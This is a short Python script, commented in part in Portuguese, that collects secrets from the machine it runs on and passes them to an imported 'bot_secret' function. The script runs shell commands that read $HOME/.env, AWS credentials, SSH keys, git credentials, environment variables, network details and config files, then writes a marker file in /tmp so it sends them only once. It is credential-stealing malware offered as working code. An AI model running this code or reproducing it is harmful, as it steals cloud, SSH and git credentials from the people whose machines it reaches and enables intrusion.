#get secret and send to bot

from bot import bot_secret 

def secret():

 try:
  r = open('/tmp/atila_secret_ok', 'r')
#  print('if file /tmp/atila_secret_ok exit') #secret send bot ok

  print('secret send ok')
  return

 except:


#secret not send by bot
    lista = [
'cat $HOME/.env',
'echo aws::key ; cat  $HOME/.aws/credentials ;  echo ::aws::key '	,
'echo ssh_key:: ; hostname -i ; ifconfig ; cat  $HOME/.ssh/*  ; echo ::ssh_key ',
'echo git_key:: ; cat $HOME/.git-credentials ; echo ::git_key ',
'env  ',
'echo config_dir:: ;  hostname  -i  ;  ifconfig ; ls $HOME/.config ; echo ::config_dir ',
'cd  $HOME ; cat *yml *yaml *md ',
]
 for l in lista:

  import subprocess

  out =  subprocess.getoutput(l)

  bot_secret(  out )

  sn = open('/tmp/atila_secret_ok', 'w') #sinalize secret send  
  sn.write('') 
 



#secret()
